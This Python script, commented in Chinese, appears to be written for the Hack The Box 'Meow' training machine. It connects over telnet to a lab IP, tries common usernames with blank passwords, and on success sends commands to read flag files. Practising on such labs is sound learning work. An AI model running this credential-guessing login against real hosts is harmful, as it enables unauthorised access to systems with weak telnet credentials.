#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
最简单的攻击脚本 - 不处理复杂协议
"""

import socket
import time

def simple_attack():
    """最简单的攻击"""
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("HTB Meow 简单攻击")
    print("=" * 60)
    print(f"目标: {host}:{port}\n")
    
    # 尝试的用户名
    usernames = ["root", "admin", "meow", "user", "guest"]
    
    for username in usernames:
        print(f"\n[*] 尝试用户名: {username}")
        print("-" * 60)
        
        try:
            # 创建连接
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((host, port))
            print("[+] 连接成功")
            
            # 等待并接收初始数据
            time.sleep(2)
            try:
                data = s.recv(4096)
                if data:
                    print(f"[+] 收到: {data.decode('utf-8', errors='ignore')[:100]}")
            except:
                pass
            
            # 发送用户名
            s.send(f"{username}\n".encode())
            time.sleep(1)
            
            # 接收密码提示
            try:
                data = s.recv(4096)
                if data:
                    print(f"[+] 收到: {data.decode('utf-8', errors='ignore')[:100]}")
            except:
                pass
            
            # 发送空密码
            s.send(b"\n")
            time.sleep(2)
            
            # 接收登录响应
            try:
                data = s.recv(4096)
                if data:
                    response = data.decode('utf-8', errors='ignore')
                    print(f"[+] 收到: {response[:200]}")
                    
                    # 检查是否成功
                    if any(x in response for x in ['$', '#', '@', 'Welcome', 'welcome']):
                        print("\n" + "=" * 60)
                        print("[+] 登录成功!")
                        print("=" * 60)
                        
                        # 尝试获取flag
                        commands = ["cat flag.txt\n", "cat /root/flag.txt\n", "ls\n"]
                        
                        for cmd in commands:
                            print(f"\n[*] 执行: {cmd.strip()}")
                            s.send(cmd.encode())
                            time.sleep(1)
                            
                            try:
                                output = s.recv(4096)
                                if output:
                                    print(output.decode('utf-8', errors='ignore'))
                            except:
                                pass
                        
                        s.close()
                        return True
            except:
                pass
            
            s.close()
            
        except Exception as e:
            print(f"[-] 错误: {e}")
    
    print("\n" + "=" * 60)
    print("[-] 所有尝试失败")
    print("=" * 60)
    print("\n可能原因:")
    print("1. Clash VPN干扰 - 临时关闭Clash重试")
    print("2. HTB机器未启动 - 访问HTB网站检查")
    print("3. 网络问题 - 检查OpenVPN连接")
    
    return False

if __name__ == "__main__":
    simple_attack()
